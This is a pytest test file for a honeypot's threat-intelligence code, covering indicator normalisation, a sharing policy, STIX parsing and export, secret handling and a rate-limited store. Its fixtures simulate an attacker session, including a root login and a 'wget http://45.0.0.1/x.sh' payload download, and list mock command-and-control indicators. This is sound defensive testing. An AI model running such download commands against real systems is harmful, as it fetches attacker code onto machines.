import json
import sqlite3
import uuid
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

from honeypot.analysis.investigations import investigate
from honeypot.common.errors import ConfigurationError, StorageError
from honeypot.config.intelligence import IndicatorType, RateLimitConfig
from honeypot.config.loader import parse_config
from honeypot.threat_intelligence import patterns, stix
from honeypot.threat_intelligence.credentials import read_secret
from honeypot.threat_intelligence.enrichment import duration, indicators_of
from honeypot.threat_intelligence.model import (
    Answer,
    FeedIndicator,
    Indicator,
    normalize,
    recognize,
)
from honeypot.threat_intelligence.policy import SharingPolicy
from honeypot.threat_intelligence.store import IntelligenceStore
from tests.activity import SENSOR, Recorded, events_of

SHA = "c" * 64
NOW = datetime.now(UTC)
DAY = timedelta(days=1)


# Indicators


@pytest.mark.parametrize(
    ("kind", "value", "expected"),
    [
        ("ip", " 9.9.9.9 ", "9.9.9.9"),
        ("ip", "2001:DB8::0001", "2001:db8::1"),
        ("ip", "999.1.1.1", None),
        ("domain", "Bad.Example.", "bad.example"),
        ("domain", "no-dot", None),
        ("domain", "a b.example", None),
        ("sha256", SHA.upper(), SHA),
        ("sha256", "abc", None),
        ("url", "HTTP://Bad.Example/Path", "http://bad.example/Path"),
        ("url", "no-url", None),
        ("url", "http://[broken", None),
        ("url", "http://a.example/" + "x" * 5000, None),
    ],
)
def test_normalize(kind: IndicatorType, value: str, expected: str | None) -> None:
    found = normalize(kind, value)
    assert (found.value if found else None) == expected


def test_recognize() -> None:
    assert recognize(SHA) == Indicator("sha256", SHA)
    assert recognize("9.9.9.9") == Indicator("ip", "9.9.9.9")
    assert recognize("http://a.example/x") == Indicator("url", "http://a.example/x")
    assert recognize("a.example") == Indicator("domain", "a.example")
    assert recognize("nothing at all") is None


# What may be shared


@pytest.mark.parametrize(
    ("kind", "value", "reason"),
    [
        ("ip", "9.9.9.9", None),
        ("domain", "c2.attacker.net", None),
        ("url", "http://45.0.0.1/x.sh", None),
        ("sha256", SHA, None),
        ("ip", "10.0.0.1", "public"),
        ("ip", "127.0.0.1", "public"),
        ("ip", "169.254.169.254", "public"),
        ("ip", "fe80::1", "public"),
        ("ip", "8.8.8.8", "address of this sensor"),
        ("ip", "45.1.2.3", "withholds"),
        ("domain", "vpn.my-company.com", "withholds"),
        ("domain", "db.internal", "private network"),
        ("url", "http://router/x", "private network"),
        ("url", "http://192.168.1.1/x", "public"),
        ("url", "http://45.0.0.1/?victim=8.8.8.8", "address of this sensor"),
        ("url", "http://45.0.0.1/?h=MY-Company.com", "withholds"),
        ("url", "http://45.0.0.1/?h=my%2Dcompany.com", "withholds"),
        ("url", "http://user:pw@45.0.0.1/", "credentials"),
        ("url", "http://45.0.0.1/?k=PLANTED-TOKEN", "canary"),
    ],
)
def test_sharing_policy(kind: IndicatorType, value: str, reason: str | None) -> None:
    policy = SharingPolicy(["my-company.com", "45.1.0.0/16"], ["8.8.8.8"], ["planted-token"])
    objection = policy.objection(Indicator(kind, value))
    if reason is None:
        assert objection is None
    else:
        assert objection is not None
        assert reason in objection


def test_a_single_file_can_be_withheld() -> None:
    assert SharingPolicy([SHA]).objection(Indicator("sha256", SHA)) is not None


# Patterns


@pytest.mark.parametrize(
    ("pattern", "expected"),
    [
        ("[ipv4-addr:value = '9.9.9.9']", ["9.9.9.9"]),
        ("[ipv4-addr:value='9.9.9.9' OR domain-name:value = 'A.example']",
         ["9.9.9.9", "a.example"]),
        ("[ipv4-addr:value = '9.9.9.9'] OR [url:value = 'http://a.example/']",
         ["9.9.9.9", "http://a.example/"]),
        ("[file:hashes.'SHA-256' = '" + SHA + "']", [SHA]),
        ("[file:hashes.MD5 = 'abc' OR file:hashes.'SHA-256' = '" + SHA + "']", [SHA]),
        ("[domain-name:value IN ('a.example', 'b.example')]", ["a.example", "b.example"]),
        ("[url:value = 'http://a.example/it\\'s']", ["http://a.example/it's"]),
        ("[process:name = 'x']", []),
        ("[ipv4-addr:value = '9.9.9.9' AND network-traffic:dst_port = 80]", None),
        ("[ipv4-addr:value != '9.9.9.9']", None),
        ("[ipv4-addr:value = '9.9.9.9'] FOLLOWEDBY [url:value = 'http://a.example/']", None),
        ("[ipv4-addr:value = '9.9.9.9'", None),
        ("[domain-name:value LIKE '%.example']", None),
        ("", None),
        ("[" * 1000, None),
        ("[url:value = '" + "x" * 70_000 + "']", None),
    ],
)  # fmt: skip
def test_patterns(pattern: str, expected: list[str] | None) -> None:
    found = patterns.indicators(pattern)
    assert ([item.value for item in found] if found is not None else None) == expected


@pytest.mark.parametrize(
    "indicator",
    [
        Indicator("ip", "9.9.9.9"),
        Indicator("ip", "2001:db8::1"),
        Indicator("domain", "a.example"),
        Indicator("url", "http://a.example/it's\\x"),
        Indicator("sha256", SHA),
    ],
)
def test_written_patterns_can_be_read(indicator: Indicator) -> None:
    assert patterns.indicators(stix.pattern(indicator)) == [indicator]


# Secrets


def test_secrets_come_from_the_environment_or_a_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("SOME_KEY", " from-environment \n")
    path = tmp_path / "key"
    path.write_text("from-file\n")
    assert read_secret("SOME_KEY", None) == "from-environment"
    assert read_secret(None, path) == "from-file"


@pytest.mark.parametrize("content", ["", "  \n", "one\ntwo", "caf\u00e9", "x" * 5000])
def test_unusable_secrets_are_refused_without_showing_them(tmp_path: Path, content: str) -> None:
    path = tmp_path / "key"
    path.write_text(content, encoding="utf-8")
    with pytest.raises(ConfigurationError) as caught:
        read_secret(None, path)
    assert "two" not in str(caught.value)
    assert "xxx" not in str(caught.value)


def test_missing_secrets_are_reported(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("SOME_KEY", raising=False)
    with pytest.raises(ConfigurationError, match="SOME_KEY is not set"):
        read_secret("SOME_KEY", None)
    with pytest.raises(ConfigurationError, match="cannot read"):
        read_secret(None, tmp_path / "missing")


# Configuration

KEY = {"api_key_env": "KEY"}


def _config(**settings: Any) -> Any:
    return parse_config({"threat_intelligence": settings}, base_dir=Path.cwd()).threat_intelligence


def test_nothing_is_used_unless_it_is_configured() -> None:
    assert _config().providers == ()


@pytest.mark.parametrize(
    ("provider", "message"),
    [
        ({"type": "virustotal", **KEY}, "share"),
        ({"type": "virustotal", "share": [], **KEY}, "share"),
        ({"type": "virustotal", "share": ["file"], **KEY}, "share"),
        ({"type": "virustotal", "share": ["ip"]}, "api_key_env or api_key_file"),
        (
            {"type": "virustotal", "share": ["ip"], "api_key_file": "k", **KEY},
            "api_key_env or api_key_file",
        ),
        ({"type": "abuseipdb", "share": ["sha256"], **KEY}, "share"),
        ({"type": "greynoise", "share": ["url"], **KEY}, "share"),
        ({"type": "misp", **KEY}, "url"),
        ({"type": "misp", "url": "http://misp.example", **KEY}, "https"),
        ({"type": "misp", "url": "ftp://misp.example", **KEY}, "https"),
        ({"type": "misp", "url": "https://user:pw@misp.example", **KEY}, "without credentials"),
        ({"type": "misp", "url": "https://misp.example/?a=b", **KEY}, "without credentials"),
        ({"type": "misp", "url": "https://m.example", "ca_file": "no.pem", **KEY}, "not found"),
        ({"type": "taxii", "url": "https://t.example", "username": "u"}, "secret_env"),
        ({"type": "otx", "api_key": "secret"}, "api_key"),
        ({"type": "unknown"}, "type"),
    ],
)  # fmt: skip
def test_wrong_providers_are_refused(provider: dict[str, Any], message: str) -> None:
    with pytest.raises(ConfigurationError, match=message):
        _config(providers=[provider])


def test_providers_need_different_names() -> None:
    misp = {"type": "misp", "url": "https://misp.example", **KEY}
    with pytest.raises(ConfigurationError, match="duplicate provider names: misp"):
        _config(providers=[misp, misp])
    assert len(_config(providers=[misp, {**misp, "name": "second"}]).providers) == 2


def test_usual_limits_are_those_of_free_accounts() -> None:
    share = {"share": ["ip"], **KEY}
    config = _config(
        providers=[{"type": name, **share} for name in ("virustotal", "abuseipdb", "greynoise")]
    )
    limits = [provider.limits.model_dump(exclude_none=True) for provider in config.providers]
    assert limits == [{"per_minute": 4, "per_day": 500}, {"per_day": 1000}, {"per_week": 50}]


def test_unknown_weights_are_refused() -> None:
    with pytest.raises(ConfigurationError, match="unknown behaviour: brute"):
        parse_config({"investigations": {"weights": {"brute": 1}}}, base_dir=Path.cwd())


# The store


@pytest.fixture
def store(tmp_path: Path) -> Any:
    store = IntelligenceStore(tmp_path / "data" / "intelligence.db")
    store.open()
    yield store
    store.close()


def _answer(value: str, fetched_at: datetime = NOW) -> Answer:
    return Answer(
        provider="p", type="ip", value=value, opinion="malicious", summary="s",
        fetched_at=fetched_at,
    )  # fmt: skip


def test_answers_are_kept_for_a_while(store: IntelligenceStore) -> None:
    indicator = Indicator("ip", "9.9.9.9")
    store.save_answer(_answer("9.9.9.9", NOW - DAY))
    assert store.answer("p", indicator, NOW - 2 * DAY) is not None
    assert store.answer("p", indicator, NOW - DAY / 2) is None
    assert store.answer("other", indicator, NOW - 2 * DAY) is None


@pytest.mark.parametrize(
    ("limits", "period", "count"),
    [
        (RateLimitConfig(per_minute=4), timedelta(minutes=1), 4),
        (RateLimitConfig(per_day=2), DAY, 2),
        (RateLimitConfig(per_week=1), 7 * DAY, 1),
    ],
)
def test_limits(
    store: IntelligenceStore, limits: RateLimitConfig, period: timedelta, count: int
) -> None:
    for number in range(count):
        assert store.reserve("p", limits, NOW + timedelta(seconds=number)) is None
    refusal = store.reserve("p", limits, NOW + timedelta(seconds=count))
    assert refusal is not None
    assert refusal.wait == period - timedelta(seconds=count)
    assert store.reserve("other", limits, NOW) is None
    assert store.reserve("p", limits, NOW + period + timedelta(milliseconds=1)) is None


def test_refused_requests_do_not_count(store: IntelligenceStore) -> None:
    limits = RateLimitConfig(per_minute=1)
    for _ in range(3):
        store.reserve("p", limits, NOW)
    assert store.requests_since("p", NOW - DAY) == 1


def test_a_pause_is_kept(store: IntelligenceStore) -> None:
    store.pause("p", NOW + timedelta(seconds=90))
    refusal = store.reserve("p", RateLimitConfig(), NOW)
    assert refusal is not None
    assert refusal.wait == timedelta(seconds=90)
    assert store.reserve("p", RateLimitConfig(), NOW + timedelta(seconds=91)) is None


def _feed(value: str, **more: Any) -> FeedIndicator:
    return FeedIndicator(Indicator("ip", value), f"about {value}", **more)


def test_feed_indicators_expire_and_are_taken_back(store: IntelligenceStore) -> None:
    items = [
        _feed("9.9.9.1"),
        _feed("9.9.9.2", expires=NOW + DAY),
        _feed("9.9.9.3", expires=NOW - DAY),
    ]
    assert store.save_indicators("f", items, NOW, 10 * DAY) == 2
    assert store.finish_feed("f", "cursor", NOW, 100) == 2

    def listed(value: str, at: datetime) -> bool:
        return bool(store.matches(["f"], Indicator("ip", value), at))

    assert listed("9.9.9.1", NOW + 9 * DAY)
    assert not listed("9.9.9.1", NOW + 10 * DAY)
    assert listed("9.9.9.2", NOW)
    assert not listed("9.9.9.2", NOW + 2 * DAY)
    store.save_indicators("f", [_feed("9.9.9.1", revoked=True)], NOW, DAY)
    assert not listed("9.9.9.1", NOW)
    assert store.matches(["other"], Indicator("ip", "9.9.9.2"), NOW) == []
    state = store.feed_state("f")
    assert state is not None
    assert (state.cursor, state.indicators) == ("cursor", 1)


def test_the_oldest_indicators_make_room(store: IntelligenceStore) -> None:
    store.save_indicators("f", [_feed(f"9.9.9.{n}") for n in range(5)], NOW, DAY)
    later = NOW + timedelta(hours=1)
    store.save_indicators("f", [_feed(f"9.9.8.{n}") for n in range(5)], later, DAY)
    assert store.finish_feed("f", None, later, 5) == 5
    assert store.matches(["f"], Indicator("ip", "9.9.9.4"), later) == []
    assert store.matches(["f"], Indicator("ip", "9.9.8.4"), later)


def test_a_database_that_is_none_is_reported(tmp_path: Path) -> None:
    path = tmp_path / "x.db"
    path.write_text("this is not a database, but long enough to be looked at " * 50)
    with pytest.raises(StorageError, match="cannot open database"):
        IntelligenceStore(path).open()


def test_a_newer_database_is_refused(tmp_path: Path) -> None:
    path = tmp_path / "x.db"
    with sqlite3.connect(path) as connection:
        connection.execute("PRAGMA user_version = 99")
    connection.close()
    with pytest.raises(StorageError, match="newer than"):
        IntelligenceStore(path).open()


@pytest.mark.parametrize(
    ("seconds", "text"),
    [(0.2, "1 second"), (59, "59 seconds"), (60, "1 minute"), (7200, "2 hours"), (90000, "1 day")],
)
def test_duration(seconds: float, text: str) -> None:
    assert duration(seconds) == text


# STIX export


def _investigation() -> Any:
    session = Recorded(source="45.0.0.9").login("root", "s3cret-password", accepted=True)
    session.command("wget http://45.0.0.1/x.sh -O /tmp/secret-name", "download")
    session.command("ping 8.8.8.8", "recon")
    session.upload(SHA).sample(SHA, "malicious")
    session.upload("d" * 64)
    (found,) = investigate(events_of(session))
    return found


def _export(**more: Any) -> dict[str, Any]:
    bundle, _ = stix.export(_investigation(), SharingPolicy(own_addresses=[SENSOR]), **more)
    assert bundle is not None
    return bundle


def test_a_bundle_describes_what_the_attacker_used() -> None:
    bundle = _export()
    kinds: dict[str, list[dict[str, Any]]] = {}
    for item in bundle["objects"]:
        kinds.setdefault(item["type"], []).append(item)
    assert {item["value"] for item in kinds["ipv4-addr"]} == {"45.0.0.9", "45.0.0.1", "8.8.8.8"}
    patterns_found = {item["pattern"] for item in kinds["indicator"]}
    assert f"[file:hashes.'SHA-256' = '{SHA}']" in patterns_found
    assert "[ipv4-addr:value = '45.0.0.9']" in patterns_found
    # Neither a file without a verdict nor a public name server is worth an alarm.
    assert not any("d" * 64 in item or "8.8.8.8" in item for item in patterns_found)
    references = {item["external_references"][0]["external_id"] for item in kinds["attack-pattern"]}
    assert {"T1105", "T1059.004"} <= references


def test_references_in_a_bundle_exist() -> None:
    bundle = _export()
    known = {item["id"] for item in bundle["objects"]}
    assert len(known) == len(bundle["objects"])
    for item in bundle["objects"]:
        kind, _, number = item["id"].partition("--")
        assert kind == item["type"]
        assert uuid.UUID(number).version == 5
        references = [item[key] for key in ("source_ref", "target_ref") if key in item]
        assert {*references, *item.get("object_refs", [])} <= known


def test_a_bundle_tells_nothing_about_the_sensor() -> None:
    text = json.dumps(_export())
    for secret in (SENSOR, "sensor-test", "s3cret-password", "secret-name"):
        assert secret not in text


def test_a_marking_is_set() -> None:
    marking = stix.MARKINGS["green"]
    objects = [item for item in _export(marking="green")["objects"] if "created" in item]
    assert objects
    assert all(item["object_marking_refs"] == [marking] for item in objects)


def test_exporting_again_gives_the_same_ids() -> None:
    investigation = _investigation()
    first, _ = stix.export(investigation, SharingPolicy())
    second, _ = stix.export(investigation, SharingPolicy())
    assert first == second


def test_nothing_is_exported_if_nothing_may_be_shared() -> None:
    (found,) = investigate(events_of(Recorded(source="10.0.0.5")))
    bundle, withheld = stix.export(found, SharingPolicy())
    assert bundle is None
    assert withheld == {"10.0.0.5": "it is not a public address"}


def test_the_most_telling_indicators_come_first() -> None:
    session = Recorded(source="45.0.0.9").upload("d" * 64).upload(SHA).sample(SHA, "malicious")
    session.command("wget http://45.0.0.1/x")
    (found,) = investigate(events_of(session))
    assert [item.value for item in indicators_of(found)] == [
        SHA,
        "d" * 64,
        "45.0.0.9",
        "http://45.0.0.1/x",
        "45.0.0.1",
    ]
